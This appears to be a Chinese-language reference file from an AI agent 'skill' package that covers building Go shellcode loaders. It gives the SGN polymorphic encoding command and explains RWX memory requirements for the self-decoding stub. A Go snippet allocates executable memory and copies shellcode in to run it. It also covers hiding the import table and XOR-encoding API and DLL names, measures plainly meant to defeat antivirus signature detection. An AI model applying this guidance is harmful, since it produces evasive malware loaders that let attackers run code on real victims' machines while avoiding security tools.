# Shellcode 编码参考

## 编码方式：SGN（Shikata Ga Nai）

本 skill 统一使用 SGN 多态编码器处理 shellcode。SGN 生成自解码 stub，运行时自动还原原始 shellcode，Go 侧无需任何解密逻辑。

---

## SGN 编码流程

### 执行命令

```bash
<skill_dir>/tools/sgn.exe -i <shellcode.bin> -o <output.bin> -a 64 -c 3
```

| 参数 | 说明 |
|------|------|
| `-i` | 输入 shellcode 文件 |
| `-o` | 输出编码后文件 |
| `-a 64` | 目标架构 x64 |
| `-c 3` | 编码轮次（3 轮，增加多态性） |

### SGN 特性

- **自解码：** 编码后的 shellcode 前端有一段解码 stub，执行时自动解密后续字节
- **多态：** 每次编码输出不同（随机密钥 + 随机垃圾指令），二进制特征每次不同
- **自修改代码：** 解码 stub 会修改自身所在内存，**必须使用 RWX 权限（`PAGE_EXECUTE_READWRITE = 0x40`）**

### 内存权限要求

SGN 解码器是自修改代码，必须分配 `PAGE_EXECUTE_READWRITE (0x40)` 权限。以下内存分配方式兼容 SGN：

| 方式 | 兼容 SGN | 原因 |
|------|----------|------|
| VirtualAlloc(0x40) | ✅ | 直接 RWX |
| VirtualAlloc(0x04) + VirtualProtect(0x20) | ❌ | RX 无写权限，解码 stub 无法自修改 |
| HeapCreate + HeapAlloc | ❌ | 堆内存不保证 RWX |
| CreateFileMapping + MapViewOfFile(0x22) | ✅ | FILE_MAP_WRITE\|FILE_MAP_EXECUTE 提供 RWX |

---

## Go 侧嵌入方式

SGN 编码后的 shellcode 直接以字节数组形式嵌入 Go 源码，无需解密函数：

```go
// shellcode 字节直接嵌入（SGN 自带解码 stub）
sc := []byte{0xXX, 0xXX, 0xXX, ...}

// 分配 RWX 内存
addr, _, _ := syscall.SyscallN(pVA, 0, uintptr(len(sc)), 0x3000, 0x40)
// 复制 shellcode
syscall.SyscallN(pRMM, addr, uintptr(unsafe.Pointer(&sc[0])), uintptr(len(sc)))
// 执行（CreateThread / Fiber / Callback 等）
```

---

## 必须的 import

- `"syscall"` `"unsafe"` — LoadLibrary/GetProcAddress/SyscallN（IAT 隐藏核心）

禁止导入 `golang.org/x/sys/windows` 和外部依赖，验证脚本会自动检测。详见 `references/verification.md`。

---

## 字符串 XOR 编码（与 shellcode 编码无关）

所有敏感字符串（DLL 名、API 名、路径）仍需 XOR 编码隐藏，这是代码层面的混淆，与 shellcode 编码方式无关。

详见 `references/randomization.md` 中的字符串 XOR 编码部分。
